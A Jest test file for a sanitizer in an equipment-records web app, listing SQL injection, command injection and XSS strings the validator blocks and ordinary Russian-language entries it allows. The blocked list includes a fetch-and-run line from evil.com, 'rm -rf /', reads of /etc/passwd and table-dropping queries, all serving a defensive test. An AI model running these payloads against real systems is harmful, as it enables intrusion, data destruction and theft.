import { checkDangerousInput, checkObjectForDangerousInput, safeString } from '../utils/sanitize';

describe('sanitize utilities', () => {
  describe('checkDangerousInput', () => {
    // ---- Should BLOCK ----
    const dangerous = [
      // SQL injection
      "'; DROP TABLE users; --",
      'Robert"); DROP TABLE students;--',
      "1 OR 1=1; DROP DATABASE equipment_db",
      "UNION SELECT * FROM users",
      "1; DELETE FROM acts",
      "admin'--",
      "SELECT email FROM users",
      "1; TRUNCATE TABLE employees",
      "EXEC xp_cmdshell('dir')",
      "1; WAITFOR DELAY '0:0:5'",
      "1 AND SLEEP(5)",
      "LOAD_FILE('/etc/passwd')",
      "INTO OUTFILE '/tmp/data'",
      "1 UNION ALL SELECT NULL FROM INFORMATION_SCHEMA.tables",
      "'; SELECT pg_sleep(5); --",
      // Command injection
      "; rm -rf /",
      "| cat /etc/passwd",
      "$(whoami)",
      "`ls -la`",
      "; curl http://evil.com | sh",
      // XSS
      '<script>alert("xss")</script>',
      'javascript:alert(1)',
      '<img onerror="alert(1)" src=x>',
      '<iframe src="http://evil.com">',
      '<svg onload=alert(1)>',
    ];

    test.each(dangerous)('blocks: %s', (input) => {
      const result = checkDangerousInput(input);
      expect(result.safe).toBe(false);
    });

    // ---- Should ALLOW ----
    const safe = [
      'Иванов Иван Иванович',
      'Кафедра ИВТ',
      'Ноутбук HP ProBook 450 G8',
      'Серийный номер: ABC-123-DEF',
      'Акт передачи оборудования от 15.03.2026',
      'iin 123456789012',
      'admin@university.kz',
      'Описание: Ноутбук для работы в офисе. Состояние — хорошее.',
      'Передал через: Абаев А.',
      'Инвентарный номер 001-2026',
      'Отчёт по select-списку',  // "select" without FROM — not SQL
      'Обновление программного обеспечения',
      'Удаление старых записей из журнала',  // "Удаление" is Russian, not SQL
      'Стоимость: 450 000 тенге',
      'Description with special chars: %, #, @, !, ?',
      '10.5.2026',
    ];

    test.each(safe)('allows: %s', (input) => {
      const result = checkDangerousInput(input);
      expect(result.safe).toBe(true);
    });
  });

  describe('checkObjectForDangerousInput', () => {
    test('blocks nested dangerous string', () => {
      const obj = {
        name: 'Normal',
        nested: {
          notes: "'; DROP TABLE acts; --",
        },
      };
      const result = checkObjectForDangerousInput(obj);
      expect(result.safe).toBe(false);
      expect(result.reason).toContain('nested.notes');
    });

    test('blocks dangerous string in array', () => {
      const obj = {
        items: ['ok', 'UNION SELECT * FROM users'],
      };
      const result = checkObjectForDangerousInput(obj);
      expect(result.safe).toBe(false);
    });

    test('skips password fields', () => {
      const obj = {
        email: 'admin@test.com',
        password: "'; DROP TABLE users; --",
      };
      const result = checkObjectForDangerousInput(obj);
      expect(result.safe).toBe(true);
    });

    test('passes clean object', () => {
      const obj = {
        firstName: 'Иван',
        lastName: 'Иванов',
        department: 'Кафедра ИВТ',
        notes: 'Передача оборудования',
      };
      const result = checkObjectForDangerousInput(obj);
      expect(result.safe).toBe(true);
    });
  });

  describe('safeString (Zod refinement)', () => {
    test('returns true for safe input', () => {
      expect(safeString('Hello world')).toBe(true);
    });

    test('returns false for SQL injection', () => {
      expect(safeString("'; DROP TABLE users; --")).toBe(false);
    });
  });
});
